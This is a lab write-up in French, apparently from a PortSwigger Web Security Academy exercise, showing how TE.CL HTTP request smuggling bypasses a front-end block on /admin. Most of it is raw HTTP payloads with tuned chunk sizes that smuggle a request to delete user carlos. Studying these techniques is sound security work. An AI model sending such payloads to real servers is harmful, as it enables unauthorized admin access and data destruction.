---
icon: right-left
---

# Bypass de la sécurité du front-end (TE.CL)

### Exploiting HTTP request smuggling to bypass front-end security controls, TE.CL vulnerability

{% embed url="https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-te-cl" %}

Le système repose sur un serveur front-end et un serveur back-end.\
Le back-end **ne gère pas le chunked encoding**, tandis que le front-end **bloque l’accès à /admin**.\
L’objectif consiste à **dissimuler une requête vers /admin** afin de supprimer l’utilisateur _carlos_.

Bien que l’application prenne en charge HTTP/2, l’exploitation repose sur des techniques propres à HTTP/1.

<figure><img src="../../.gitbook/assets/{20C6DC9D-BE61-4C0A-BDC5-89B58E1DDB45}.png" alt=""><figcaption></figcaption></figure>

#### **Observation initiale**

Le front-end interprète correctement `Transfer-Encoding: chunked`.\
On envoie d’abord une requête simple :

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 5
Transfer-Encoding: chunked

0


```

#### **Construction de la requête smuggled**

On injecte une **nouvelle requête complète** dans le corps chunked.

#### **Modèle préparatoire**

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: size
Transfer-Encoding: chunked

size
GET /admin HTTP/1.1
Host: localhost
Content-Length: size

test=testing
0


```

#### **Ajustement des tailles**

On fixe une `Content-Length` minimale côté front-end, puis un chunk contenant la requête smuggled :

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 4
Transfer-Encoding: chunked

48
GET /admin HTTP/1.1
Host: localhost
Content-Length: 22

test=testing
0


```

Le serveur interprète bien la requête injectée.

<figure><img src="../../.gitbook/assets/{B9C15BE1-7D7A-4448-8E51-67ABD9ABB33C}.png" alt=""><figcaption></figcaption></figure>

#### **Injection de la requête finale pour supprimer Carlos**

On remplace la requête cible par une suppression de l’utilisateur :

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 4
Transfer-Encoding: chunked

48
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 22

test=testing
0


```

Cette requête smuggled est ensuite traitée directement par le back-end, contournant totalement le filtrage du front-end.

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 4
Transfer-Encoding: chunked

5f
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 22

test=testing
0


```

<figure><img src="../../.gitbook/assets/{E7DCC28F-7EBE-4F45-ABA4-48E8212AADEB}.png" alt=""><figcaption></figcaption></figure>
